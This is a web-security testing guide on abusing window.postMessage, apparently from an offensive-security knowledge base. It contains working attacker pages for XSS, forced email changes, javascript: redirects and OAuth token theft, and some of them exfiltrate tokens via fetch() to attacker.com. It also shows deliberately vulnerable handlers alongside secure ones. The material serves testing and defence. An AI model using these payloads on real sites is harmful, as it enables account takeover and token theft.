# postMessage Abuse

> **OWASP Mapping:** WSTG-CLNT-11 — Testing for Cross-Origin Resource Sharing
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-346
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

The `window.postMessage()` API enables cross-origin communication between windows (iframes, popups, parent windows). While designed as a safe alternative to direct cross-origin DOM access, its security depends entirely on correct implementation — specifically, validating the origin of incoming messages and restricting the target origin of outgoing messages. When these checks are missing or flawed, attackers can inject malicious messages into applications or intercept sensitive data being transmitted between windows.

postMessage vulnerabilities are prevalent in single sign-on (SSO) flows, third-party widget integrations, payment processing iframes, and any architecture where multiple origins need to communicate. The attack surface is often invisible to traditional security scanning because the vulnerability exists in client-side JavaScript logic rather than HTTP request/response patterns.

## Technical Deep-Dive

### postMessage API Overview

Sending a message:

```javascript
// targetWindow.postMessage(message, targetOrigin)
iframe.contentWindow.postMessage('hello', 'https://trusted.com');
window.opener.postMessage({type: 'auth', token: 'abc'}, 'https://app.com');
```

Receiving a message:

```javascript
window.addEventListener('message', function(event) {
  // event.origin — origin of the sender
  // event.data — the message content
  // event.source — reference to the sender window
  console.log('From:', event.origin, 'Data:', event.data);
});
```

### Missing or Weak Origin Validation

#### No Origin Check (Critical)

```javascript
// VULNERABLE — accepts messages from any origin
window.addEventListener('message', function(event) {
  document.getElementById('content').innerHTML = event.data;
});
```

An attacker can send arbitrary messages from their page:

```html
<iframe src="https://target.com/page" id="victim"></iframe>
<script>
document.getElementById('victim').onload = function() {
  this.contentWindow.postMessage('<img src=x onerror=alert(document.domain)>', '*');
};
</script>
```

#### Weak Origin Validation

```javascript
// VULNERABLE — substring match
window.addEventListener('message', function(event) {
  if (event.origin.indexOf('trusted.com') > -1) {
    // Bypassable with: https://trusted.com.attacker.com
    processMessage(event.data);
  }
});

// VULNERABLE — endsWith check
window.addEventListener('message', function(event) {
  if (event.origin.endsWith('.trusted.com')) {
    // Bypassable with: https://attackertrusted.com (no dot prefix check)
    // Actually safe if dot is checked, but often implemented wrong
    processMessage(event.data);
  }
});

// VULNERABLE — regex without anchoring
window.addEventListener('message', function(event) {
  if (/trusted\.com/.test(event.origin)) {
    // Bypassable with: https://trusted.com.attacker.com
    processMessage(event.data);
  }
});

// VULNERABLE — startsWith without protocol
window.addEventListener('message', function(event) {
  if (event.origin.startsWith('https://trusted')) {
    // Bypassable with: https://trustedattacker.com
    processMessage(event.data);
  }
});
```

Secure implementation:

```javascript
window.addEventListener('message', function(event) {
  if (event.origin !== 'https://trusted.com') return;
  processMessage(event.data);
});
```

### Sending Malicious Messages

#### XSS via postMessage

If the handler uses `innerHTML` or other dangerous sinks:

```javascript
// Target's vulnerable handler
window.addEventListener('message', function(event) {
  document.getElementById('output').innerHTML = event.data.html;
});
```

Attacker's page:

```html
<iframe src="https://target.com/page" id="target"></iframe>
<script>
window.onload = function() {
  document.getElementById('target').contentWindow.postMessage(
    {html: '<img src=x onerror=alert(document.domain)>'},
    '*'
  );
};
</script>
```

#### Action Triggering via postMessage

If the handler performs actions based on message content:

```javascript
// Target's handler
window.addEventListener('message', function(event) {
  if (event.data.action === 'delete') {
    deleteAccount(event.data.userId);
  }
  if (event.data.action === 'updateEmail') {
    updateEmail(event.data.newEmail);
  }
});
```

Attacker's page:

```html
<iframe src="https://target.com/settings" id="target"></iframe>
<script>
window.onload = function() {
  var target = document.getElementById('target').contentWindow;
  target.postMessage({action: 'updateEmail', newEmail: 'attacker@evil.com'}, '*');
};
</script>
```

#### URL Navigation via postMessage

```javascript
// Target's handler
window.addEventListener('message', function(event) {
  if (event.data.redirect) {
    window.location = event.data.redirect;
  }
});
```

Exploitation for open redirect or JavaScript execution:

```html
<iframe src="https://target.com" id="target"></iframe>
<script>
document.getElementById('target').contentWindow.postMessage(
  {redirect: 'javascript:alert(document.domain)'},
  '*'
);
</script>
```

### Listening for Leaked Sensitive Data

#### Intercepting Outgoing Messages

If the target sends sensitive data via postMessage to its opener or parent:

```javascript
// Target application code
window.opener.postMessage({token: 'secret_auth_token'}, '*');
// Using '*' as targetOrigin means ANY window can receive this
```

Attacker's page opens the target:

```html
<script>
var popup = window.open('https://target.com/callback');

window.addEventListener('message', function(event) {
  // Capture the leaked token
  console.log('Stolen token:', event.data.token);
  fetch('https://attacker.com/steal?token=' + event.data.token, {mode: 'no-cors'});
});
</script>
```

#### Race Condition in postMessage

Some applications send tokens via postMessage immediately after page load. The attacker must ensure their listener is registered before the message is sent:

```html
<script>
// Register listener BEFORE opening the target
window.addEventListener('message', function(event) {
  fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify(event.data),
    mode: 'no-cors'
  });
});

// Open target that sends sensitive postMessage to opener
var popup = window.open('https://target.com/sso/callback');
</script>
```

### iframe + postMessage Attack Chains

#### Nested iframe Communication

```html
<!-- Attacker page embeds target in iframe -->
<iframe src="https://target.com/widget" id="widget"></iframe>

<script>
// Target widget communicates with its parent via postMessage
// Attacker's page is now the parent and receives all messages
window.addEventListener('message', function(event) {
  console.log('Intercepted:', event.origin, event.data);

  // Replay modified messages back to the widget
  document.getElementById('widget').contentWindow.postMessage(
    {modified: true, data: event.data},
    'https://target.com'
  );
});
</script>
```

#### iframe Sandbox Interaction

```html
<!-- Sandboxed iframe still receives postMessage -->
<iframe src="https://target.com"
  sandbox="allow-scripts"
  id="sandboxed"></iframe>

<script>
// Can still send messages to sandboxed iframes
document.getElementById('sandboxed').contentWindow.postMessage('test', '*');
</script>
```

### OAuth/SSO Token Theft via postMessage

Many OAuth flows use postMessage to pass tokens between windows:

```javascript
// Common OAuth callback pattern
// oauth-callback.html on target.com
var params = new URLSearchParams(location.hash.substring(1));
var token = params.get('access_token');
window.opener.postMessage({type: 'oauth_token', token: token}, '*');
// BUG: targetOrigin is '*' — any opener receives the token
```

Attack flow:

1. Attacker opens `https://target.com/oauth/authorize?redirect_uri=https://target.com/callback`
2. User authenticates and is redirected to callback
3. Callback page sends token via postMessage to `window.opener`
4. Attacker's page (the opener) receives the token

```html
<script>
window.addEventListener('message', function(e) {
  if (e.data && e.data.token) {
    // Attacker now has the victim's OAuth token
    fetch('https://attacker.com/steal?token=' + e.data.token, {mode: 'no-cors'});
  }
});
window.open('https://target.com/oauth/authorize?client_id=legitimate_app&response_type=token');
</script>
```

### Burp Suite: DOM Invader postMessage Mode

DOM Invader has dedicated postMessage interception capabilities:

1. **Enable postMessage interception**: In DOM Invader settings, toggle "postMessage interception"
2. **Browse target**: Navigate through the application normally
3. **Review messages**: DOM Invader logs all postMessage calls with:
   - Sender origin
   - Message content
   - Handler code (the event listener function)
   - Whether origin validation is present
4. **Identify weak handlers**: DOM Invader flags handlers without origin checks
5. **Replay/modify messages**: Edit and resend messages to test handler behavior
6. **Auto-detect sinks**: DOM Invader traces if message data flows into dangerous sinks (innerHTML, eval, location)

### Discovery Methodology

Finding postMessage usage in an application:

```javascript
// In browser console — monitor all incoming messages
window.addEventListener('message', function(e) {
  console.log('postMessage received:', {
    origin: e.origin,
    data: e.data,
    source: e.source
  });
});

// Search JavaScript source for postMessage usage
// In DevTools > Sources > Search (Ctrl+Shift+F):
// Search for: postMessage
// Search for: addEventListener.*message
// Search for: onmessage
```

Using Burp:

1. **Search**: In Target > Site map, search response bodies for `postMessage` and `addEventListener.*message`
2. **JavaScript analysis**: Burp's JavaScript analysis engine can identify postMessage handlers
3. **DOM Invader**: Automated detection (recommended)

### Testing Checklist

```
[ ] Search all JavaScript for postMessage senders and receivers
[ ] Check each receiver for origin validation
[ ] Test origin validation bypass (substring, regex, endsWith)
[ ] Check if sensitive data is sent with targetOrigin '*'
[ ] Test sending malicious messages to handlers
[ ] Check if message data reaches dangerous sinks
[ ] Test in OAuth/SSO flows for token leakage
[ ] Check popup/iframe communication patterns
[ ] Use DOM Invader for automated discovery
[ ] Document all postMessage communication channels
```

## Detection & Mitigation Awareness

Secure postMessage implementation:

- **Always validate origin**: Use strict equality (`===`) against expected origin
- **Never use `*` as targetOrigin** when sending sensitive data
- **Validate message structure**: Check message format and type before processing
- **Avoid dangerous sinks**: Do not pass message data directly to innerHTML, eval, or location

Detection challenges:

- postMessage communication is not visible in HTTP traffic
- No server-side logs for client-side message passing
- Dynamic JavaScript analysis required for discovery
- Obfuscated code may hide postMessage usage

## Cross-References

- [DOM XSS](xss-dom.md) — postMessage as a DOM XSS source
- [OAuth/OIDC Attacks](../04-authentication-attacks/oauth-oidc-attacks.md) — Token theft via postMessage in OAuth flows
- [CORS Misconfiguration](cors-misconfiguration.md) — Related cross-origin trust issues
- [Clickjacking](clickjacking.md) — iframe-based attacks that may involve postMessage

## References

- OWASP Testing Guide: Testing Cross-Origin Resource Sharing (WSTG-CLNT-11)
- MDN Web Docs: Window.postMessage()
- CWE-346: Origin Validation Error
- PortSwigger Web Security Academy: DOM-Based Vulnerabilities
- PortSwigger DOM Invader documentation
